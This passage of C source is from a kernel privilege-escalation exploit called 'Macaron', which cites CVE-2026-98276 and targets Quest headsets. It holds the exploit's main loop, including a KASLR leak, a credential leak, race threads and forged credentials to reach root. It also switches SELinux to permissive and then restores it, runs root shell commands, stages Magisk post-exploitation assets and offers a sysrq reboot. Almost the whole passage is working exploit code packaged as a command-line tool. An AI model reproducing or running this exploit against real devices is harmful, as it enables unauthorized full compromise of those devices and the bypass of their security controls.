	int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	size_t off = 0;

	if (fd < 0) {
		fprintf(stderr, "[!] open %s failed errno=%d\n", path, errno);
		return -1;
	}
	while (off < len) {
		ssize_t n = write(fd, p + off, len - off);

		if (n < 0) {
			if (errno == EINTR)
				continue;
			close(fd);
			fprintf(stderr, "[!] write %s failed errno=%d\n", path, errno);
			return -1;
		}
		if (n == 0) {
			close(fd);
			return -1;
		}
		off += (size_t)n;
	}
	close(fd);
	return 0;
}

/* Create the post-ex/proof files now, while SELinux is still Enforcing, so their
 * labels stay valid after the chain temporarily disables enforcement. */
static void precreate_files(void)
{
	static const struct {
		const char *path;
		mode_t mode;
	} files[] = {
		{ PROOF_PATH, 0644 },
		{ POSTEX_APK_PATH, 0644 },
		{ POSTEX_SINGULARITY_PATH, 0755 },
		{ POSTEX_SH_PATH, 0755 },
		{ POSTEX_LOG_PATH, 0644 },
		{ SL_RESULT_PATH, 0644 },
		{ POSTEX_DONE_PATH, 0644 },
		{ POSTEX_PM_OUT_PATH, 0644 },
	};
	unsigned int i;

	for (i = 0; i < sizeof(files) / sizeof(files[0]); i++) {
		int fd = open(files[i].path, O_WRONLY | O_CREAT, files[i].mode);

		if (fd >= 0)
			close(fd);
	}
}

static int stage_postex_assets(void)
{
	size_t apk_len = (size_t)(_binary_singularity_Magisk_apk_end -
				  _binary_singularity_Magisk_apk_start);
	size_t sh_len = (size_t)(_binary_singularity_magisk_sh_end -
				 _binary_singularity_magisk_sh_start);
	size_t post_len = (size_t)(_binary_postex_sh_end -
				   _binary_postex_sh_start);

	if (write_blob(POSTEX_APK_PATH, _binary_singularity_Magisk_apk_start,
		       apk_len) != 0 ||
	    write_blob(POSTEX_SINGULARITY_PATH,
		       _binary_singularity_magisk_sh_start, sh_len) != 0 ||
	    write_blob(POSTEX_SH_PATH, _binary_postex_sh_start, post_len) != 0 ||
	    write_blob(POSTEX_LOG_PATH, "", 0) != 0 ||
	    write_blob(SL_RESULT_PATH, "", 0) != 0)
		return -1;
	unlink(POSTEX_DONE_PATH);
	printf("[+] staged post-ex assets: Magisk APK %zu bytes, singularity %zu bytes, "
	       "postex %zu bytes\n", apk_len, sh_len, post_len);
	return 0;
}

/* Reload the live SELinux policy via /sys/fs/selinux/load.  With initialized=1
 * this takes the normal SID-preserving reload path; security_load_policycaps()
 * restores policycap[] and android_netlink_* from the policy.  This is the same
 * thing magiskpolicy --live does when -M is used. */
static int selinux_reload_policy(void)
{
	size_t len = 0;
	unsigned char *buf = read_whole_file("/sys/fs/selinux/policy", &len);
	int fd;
	ssize_t w;
	int e;

	if (!buf || len == 0) {
		fprintf(stderr, "[-] cannot read live SELinux policy\n");
		free(buf);
		return -1;
	}
	fd = open("/sys/fs/selinux/load", O_WRONLY);
	if (fd < 0) {
		fprintf(stderr, "[-] open /sys/fs/selinux/load errno=%d\n", errno);
		free(buf);
		return -1;
	}
	w = write(fd, buf, len);
	e = errno;
	close(fd);
	free(buf);
	if (w != (ssize_t)len) {
		fprintf(stderr, "[-] SELinux policy reload failed: write=%zd/%zu errno=%d\n",
			w, len, e);
		return -1;
	}
	printf("[+] SELinux policy reloaded (%zu bytes, normal SID-preserving path)\n",
	       len);
	return 0;
}

static int selinux_set_enforce(int on)
{
	int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
	char c = on ? '1' : '0';
	ssize_t w;

	if (fd < 0) {
		fprintf(stderr, "[-] open /sys/fs/selinux/enforce errno=%d\n", errno);
		return -1;
	}
	w = write(fd, &c, 1);
	close(fd);
	if (w != 1) {
		fprintf(stderr, "[-] setenforce write errno=%d\n", errno);
		return -1;
	}
	return read_enforce() == on ? 0 : -1;
}

static int read_policycap(const char *name)
{
	char path[128];

	snprintf(path, sizeof(path),
		 "/sys/fs/selinux/policy_capabilities/%s", name);
	return read_int_file(path);
}

static int root_payload(void)
{
	char cmd[768];
	int magisk_ok = 0;
	int reload_ok = -1;

	printf("[+] uid=%d euid=%d gid=%d egid=%d\n", getuid(), geteuid(),
	       getgid(), getegid());
	if (syscall(SYS_setgid, 0) == 0)
		printf("[+] setgid(0) ok: gid=%d egid=%d\n", getgid(), getegid());

	/*
	 * The forged credential's bitmasks are pointer values, so the main thread
	 * may lack CAP_FOWNER/DAC_OVERRIDE.  A shell exec'd while uid==0 derives
	 * its permitted/effective sets from cap_bset|cap_inheritable: Phase 3 raises
	 * those for Q2/Quest Pro, and Quest 3/3S already have a full bounding set.
	 */
	snprintf(cmd, sizeof(cmd),
		 "printf 'uid=0 euid=0 -- CVE-2026-98276 Macaron\\n' > %s && "
		 "chown 0:0 %s && chmod 0644 %s && "
		 "echo '[+] root shell:' && id && ls -lZ %s",
		 PROOF_PATH, PROOF_PATH, PROOF_PATH, PROOF_PATH);
	run_root_shell(cmd);

	if (g_run_cmd)
		run_root_shell(g_run_cmd);

	if (g_do_reboot) {
		printf("[*] rebooting via sysrq (skips Magisk/cleanup; reboot restores SELinux)\n");
		sync();
		run_root_shell("echo 1 > /proc/sys/kernel/sysrq; "
			       "echo b > /proc/sysrq-trigger");
		sleep(2);
		return 0;
	}

	if (g_magisk) {
		if (stage_postex_assets() == 0) {
			printf("[*] starting Singularity Magisk post-ex (tmpfs, no boot patch)\n");
			run_root_shell("rm -f " POSTEX_DONE_PATH "; sh " POSTEX_SH_PATH);
			run_root_shell("cat " POSTEX_LOG_PATH);
			if (file_contains(SL_RESULT_PATH, "sl_magisk_sepolicy=ok")) {
				magisk_ok = 1;
				printf("[+] Magisk policy load confirmed (magiskpolicy --live)\n");
			} else {
				fprintf(stderr, "[!] Magisk policy load not confirmed; "
						"will reload the stock policy\n");
			}
			if (file_contains(SL_RESULT_PATH, "sl_magisk=ok"))
				printf("[+] Magisk daemon up; MagiskSU granted to uid 2000/0\n");
			else
				fprintf(stderr, "[!] Magisk daemon start not confirmed "
						"(see " POSTEX_LOG_PATH ")\n");
		} else {
			fprintf(stderr, "[!] failed to stage post-ex assets\n");
		}
	}

	/* Restore SELinux: Magisk's magiskpolicy --live already reloaded the policy
	 * if it succeeded; otherwise reload the stock policy ourselves.  Either way
	 * the reload takes the normal initialized=1 path and restores policycap[]/
	 * android_netlink_* exactly. */
	if (!magisk_ok)
		reload_ok = selinux_reload_policy();
	else
		reload_ok = 0;

	if (reload_ok == 0 && selinux_set_enforce(1) == 0) {
		printf("[+] SELinux restored: enforcing=1 "
		       "(netpeer=%d openperm=%d extsock=%d alwaysnet=%d cgroup=%d "
		       "nnp=%d genfs=%d ioctl=%d)\n",
		       read_policycap("network_peer_controls"),
		       read_policycap("open_perms"),
		       read_policycap("extended_socket_class"),
		       read_policycap("always_check_network"),
		       read_policycap("cgroup_seclabel"),
		       read_policycap("nnp_nosuid_transition"),
		       read_policycap("genfs_seclabel_symlinks"),
		       read_policycap("ioctl_skip_cloexec"));
		if (g_magisk && magisk_ok) {
			printf("[*] verifying Magisk su under Enforcing ...\n");
			run_root_shell("if command -v su >/dev/null 2>&1; then "
				       "su -c 'id; getenforce'; "
				       "else /debug_ramdisk/su -c 'id; getenforce'; "
				       "fi 2>&1");
		}
		return 0;
	}
	fprintf(stderr, "[-] SELinux restore failed (enforce=%d); the kernel is "
		"permissive and needs a reboot to reset.\n", read_enforce());
	return 1;
}

/* ------------------------------------------------------------------ */
/* CLI                                                                 */
/* ------------------------------------------------------------------ */

static void usage(const char *p)
{
	fprintf(stderr,
		"usage: %s -t <target.json|targets_dir> [-a attempts] [-n pool] [-s scans]\n"
		"          [-d delay_us] [-S spin_base] [-W spin_step] [-P spin_period]\n"
		"          [-r spray] [-v] [-M|--magisk] [-c cmd] [-R] [-k kbase_hex] [-u uid]\n"
		"          [--reclaim auto|io_uring|af_unix]\n"
		"\n"
		"  -t  target JSON file (required), or a directory of target JSONs; a\n"
		"      directory is auto-filtered by ro.build.version.incremental\n"
		"  --reclaim MODE auto (default) prefers the AF_UNIX stream 32 KB page-frag\n"
		"                 reclaim and falls back to io_uring if it is unavailable;\n"
		"                 io_uring/af_unix force a mode\n"
		"  -M, --magisk   after root, start Singularity Magisk (tmpfs, no boot patch),\n"
		"                 grant MagiskSU to uid 2000/0, then restore SELinux enforcing\n"
		"  -R, --reboot   reboot via SysRq right after root (skips Magisk/cleanup;\n"
		"                 the reboot resets SELinux state)\n"
		"  -c CMD         run CMD as root before Magisk/cleanup (debug)\n"
		"  default        restore SELinux enforcing (normal policy reload + setenforce 1)\n"
		"                 without rebooting\n",
		p);
}

int main(int argc, char **argv)
{
	pthread_t tb, tr, tbo, tc;
	struct rlimit rl;
	uint64_t t0;
	int i, rooted = 0;
	int phase2_start = -1;
	int phase3_start = -1;
	int root_rc = 0;
	uint64_t kbase_override = 0;
	const char *target_arg = NULL;

	for (i = 1; i < argc; i++) {
		if ((!strcmp(argv[i], "-t") || !strcmp(argv[i], "--target")) &&
		    i + 1 < argc)
			target_arg = argv[++i];
		else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
			usage(argv[0]);
			return 0;
		} else if (!strcmp(argv[i], "-t") || !strcmp(argv[i], "--target")) {
			fprintf(stderr, "[-] -t requires a target JSON path or directory\n");
			usage(argv[0]);
			return 2;
		}
	}
	if (!target_arg) {
		fprintf(stderr, "[-] -t <target.json|targets-dir> is required\n");
		usage(argv[0]);
		return 2;
	}
	if (load_target_arg(target_arg) != 0)
		return 1;

	g_max_attempts = g_t.max_attempts;
	g_pool_n = g_t.pool_n;
	g_scans = g_t.scans;
	g_close_delay_ns = g_t.close_delay_ns;
	g_spin_base_ns = g_t.spin_base_ns;
	g_spin_step_ns = g_t.spin_step_ns;
	g_spin_period = g_t.spin_period;
	g_timeout_ns = g_t.timeout_ns;
	g_spray = g_t.spray;
	g_fake_page_size = g_t.fake_page_size;
	g_slot_size = g_t.fake_slot_size;
	g_attr_len = g_t.attr_len;

	for (i = 1; i < argc; i++) {
		if ((!strcmp(argv[i], "-t") || !strcmp(argv[i], "--target")) &&
		    i + 1 < argc) {
			i++;
		} else if (!strcmp(argv[i], "-a") && i + 1 < argc)
			g_max_attempts = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-n") && i + 1 < argc)
			g_pool_n = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-s") && i + 1 < argc)
			g_scans = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-d") && i + 1 < argc)
			g_close_delay_ns = strtoull(argv[++i], NULL, 0) * 1000ULL;
		else if (!strcmp(argv[i], "-S") && i + 1 < argc)
			g_spin_base_ns = strtoull(argv[++i], NULL, 0);
		else if (!strcmp(argv[i], "-W") && i + 1 < argc)
			g_spin_step_ns = strtoull(argv[++i], NULL, 0);
		else if (!strcmp(argv[i], "-P") && i + 1 < argc)
			g_spin_period = strtoull(argv[++i], NULL, 0);
		else if (!strcmp(argv[i], "-r") && i + 1 < argc)
			g_spray = atoi(argv[++i]);
		else if (!strcmp(argv[i], "--reclaim") && i + 1 < argc) {
			const char *m = argv[++i];

			if (!strcmp(m, "auto"))
				g_reclaim_arg = RECLAIM_AUTO;
			else if (!strcmp(m, "io_uring"))
				g_reclaim_arg = RECLAIM_IO_URING;
			else if (!strcmp(m, "af_unix"))
				g_reclaim_arg = RECLAIM_AF_UNIX;
			else {
				fprintf(stderr, "[-] unknown --reclaim mode: %s\n", m);
				return 2;
			}
		}
		else if (!strcmp(argv[i], "-k") && i + 1 < argc)
			kbase_override = strtoull(argv[++i], NULL, 16);
		else if (!strcmp(argv[i], "-v") || !strcmp(argv[i], "--verbose"))
			g_verbose = 1;
		else if (!strcmp(argv[i], "-u") && i + 1 < argc)
			g_drop_uid = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-c") && i + 1 < argc)
			g_run_cmd = argv[++i];
		else if (!strcmp(argv[i], "-M") || !strcmp(argv[i], "--magisk"))
			g_magisk = 1;
		else if (!strcmp(argv[i], "-R") || !strcmp(argv[i], "--reboot"))
			g_do_reboot = 1;
		else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
			usage(argv[0]);
			return 0;
		} else {
			usage(argv[0]);
			return 2;
		}
	}
	setvbuf(stdout, NULL, _IONBF, 0);
	if (g_scans < 0)
		g_scans = 0;
	if (g_scans > 448)
		g_scans = 448;
	if (g_spin_period < 1)
		g_spin_period = 1;
	if (g_spray < 1)
		g_spray = 1;
	if (g_spray > MAX_SPRAY)
		g_spray = MAX_SPRAY;
	g_reclaim_mode = select_reclaim_mode(g_reclaim_arg, &g_t);
	if (g_reclaim_mode < 0)
		return 1;
	g_freq = ({
		uint64_t v;
		__asm__ volatile("mrs %0, cntfrq_el0" : "=r"(v));
		v;
	});
	if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
		rl.rlim_cur = rl.rlim_max;
		setrlimit(RLIMIT_NOFILE, &rl);
	}
	pin_cpu(3);

	g_fake_page = calloc(1, (size_t)g_fake_page_size);
	g_attr_buf = calloc(1, (size_t)g_attr_len);
	if (!g_fake_page || !g_attr_buf) {
		fprintf(stderr, "[-] out of memory (fake page / attr buffer)\n");
		return 1;
	}
	for (i = 0; i < MAX_SPRAY; i++) {
		g_unix_tx[i] = -1;
		g_unix_rx[i] = -1;
	}
	if (g_reclaim_mode == RECLAIM_AF_UNIX && setup_unix_reclaim() != 0)
		return 1;

	printf("[*] macaron uid=%d cpu_freq=%llu target=%s build=%s pool=%d scans=%d "
	       "spray=%d delay=%lluns\n", getuid(), (unsigned long long)g_freq,
	       g_t.name, g_t.build_incremental, g_pool_n, g_scans, g_spray,
	       (unsigned long long)g_close_delay_ns);
	printf("[*] kernel=%s text_static=%#llx (target: %s) cfi=%d io_uring=%d "
	       "af_unix_stream=%d cap_bset_raise=%d reclaim=%s kaslr_reg=%s\n",
	       g_t.kernel_release, (unsigned long long)g_t.text_static,
	       target_arg, g_t.feature_cfi, g_t.feature_io_uring,
	       g_t.feature_af_unix_stream, g_t.feature_cap_bset_raise,
	       reclaim_name(g_reclaim_mode),
	       g_t.kaslr_leak_register);
	if (g_drop_uid >= 0) {
		if (setresgid(g_drop_uid, g_drop_uid, g_drop_uid) != 0 ||
		    setresuid(g_drop_uid, g_drop_uid, g_drop_uid) != 0) {
			fprintf(stderr, "[-] drop uid to %d failed errno=%d\n",
				g_drop_uid, errno);
			return 1;
		}
		printf("[*] dropped to uid=%d gid=%d\n", getuid(), getgid());
	}

	if (kbase_override)
		g_kbase = kbase_override;
	else if (leak_kaslr() != 0) {
		fprintf(stderr, "[-] KASLR leak failed\n");
		return 1;
	}
	printf("[*] _text=%#llx selinux_state=%#llx modprobe_path=%#llx "
	       "sk_data_ready_target=%#llx\n",
	       (unsigned long long)g_kbase,
	       (unsigned long long)(g_kbase + g_t.selinux_state),
	       (unsigned long long)(g_kbase + g_t.modprobe_path),
	       (unsigned long long)(g_kbase + g_t.sk_data_ready_target));
	build_fake_page();
	memset(g_attr_buf, 0, (size_t)g_attr_len);
	for (i = 0; i + 4 <= (int)g_attr_len; i += 4) {
		g_attr_buf[i] = 4;        /* nla_len = 4 */
		g_attr_buf[i + 1] = 0;
		g_attr_buf[i + 2] = 1;    /* nla_type = 1 */
		g_attr_buf[i + 3] = 0;
	}
	/* Create proof/post-ex files now, while SELinux still labels inodes. */
	precreate_files();

	g_tfd = timerfd_create(CLOCK_MONOTONIC, 0);
	if (g_tfd < 0) {
		perror("timerfd_create");
		return 1;
	}
	g_txfd = socket(AF_INET, SOCK_DGRAM, 0);
	if (g_txfd < 0) {
		perror("socket tx");
		return 1;
	}
	for (i = 0; i < MAX_SPRAY; i++) {
		g_spray_fd[i] = -1;
		g_spray_map[i] = NULL;
	}
	if (pthread_create(&tb, NULL, binder_thread, NULL) != 0 ||
	    pthread_create(&tr, NULL, race_thread, NULL) != 0 ||
	    pthread_create(&tbo, NULL, bouncer_thread, NULL) != 0 ||
	    pthread_create(&tc, NULL, closer_thread, NULL) != 0) {
		fprintf(stderr, "[-] pthread_create failed\n");
		return 1;
	}
	usleep(100000);

	t0 = rd_cnt();
	for (i = 0; i < g_max_attempts; i++) {
		int r;

		r = make_attempt(i);
		if (r < 0)
			printf("[!] attempt %d setup error\n", i);
		cleanup_spray();
		if (g_phase == 1) {
			if (read_enforce() == 0) {
				printf("[+] phase1 ok at attempt %d (%.2fs)\n",
				       i + 1,
				       (double)ticks_ns(rd_cnt() - t0) / 1e9);
				g_cred_addr = perf_cred_leak(2000);
				if (!g_cred_addr) {
					fprintf(stderr, "[-] cred leak failed\n");
					break;
				}
				g_cap_val = g_kbase + g_t.modprobe_path +
					    g_t.cap_addend;
				g_phase = 2;
				build_fake_page();
				phase2_start = i + 1;
				printf("[+] phase2: cred=%#llx cap_val=%#llx\n",
				       (unsigned long long)g_cred_addr,
				       (unsigned long long)g_cap_val);
			}
		} else if (g_phase == 2) {
			syscall(SYS_setgid, 0);
			syscall(SYS_setuid, 0);
			if (getuid() == 0) {
				printf("[+] ROOT at attempt %d (phase2 %d, "
				       "%.2fs)\n", i + 1,
				       i + 1 - phase2_start,
				       (double)ticks_ns(rd_cnt() - t0) / 1e9);
				if (g_t.feature_cap_bset_raise) {
					if (setup_cap_raise_phase3() == 0) {
						phase3_start = i + 1;
						continue;
					}
					fprintf(stderr, "[!] phase3 cap_bset raise "
						"setup failed; continuing without it\n");
				}
				rooted = 1;
				syscall(SYS_setgid, 0);
				root_rc = root_payload();
				break;
			}
		} else {
			if (cap_raise_done()) {
				rooted = 1;
				printf("[+] cap_bset raised at attempt %d (phase3 %d, "
				       "%.2fs)\n", i + 1,
				       i + 1 - phase3_start,
				       (double)ticks_ns(rd_cnt() - t0) / 1e9);
				root_rc = root_payload();
				break;
			}
		}
		if (g_verbose && (i < 20 || (i % 100) == 0))
			printf("[*] attempt %d phase=%d elapsed=%.2fs perm=%d\n",
			       i + 1, g_phase,
			       (double)ticks_ns(rd_cnt() - t0) / 1e9,
			       read_enforce());
		if (!g_verbose && (i % 2000) == 1999)
			printf("[*] attempt %d phase=%d elapsed=%.2fs\n",
			       i + 1, g_phase,
			       (double)ticks_ns(rd_cnt() - t0) / 1e9);
	}
	if (!rooted) {
		if (getuid() == 0) {
			fprintf(stderr, "[!] cap_bset raise did not complete after %d "
				"attempts; continuing as root without it\n", i);
			rooted = 1;
			root_rc = root_payload();
		} else {
			printf("[-] no root after %d attempts (%.2fs)\n", i,
			       (double)ticks_ns(rd_cnt() - t0) / 1e9);
			if (g_phase >= 2)
				fprintf(stderr, "[-] SELinux is permissive (initialized=1); "
					"reboot the device to restore it.\n");
		}
	}
	g_stop = 1;
	{
		struct itimerspec its;

		memset(&its, 0, sizeof(its));
		its.it_value.tv_nsec = 1;
		timerfd_settime(g_tfd, 0, &its, NULL);
	}
	fflush(stdout);
	if (rooted)
		return root_rc;
	return 1;
}
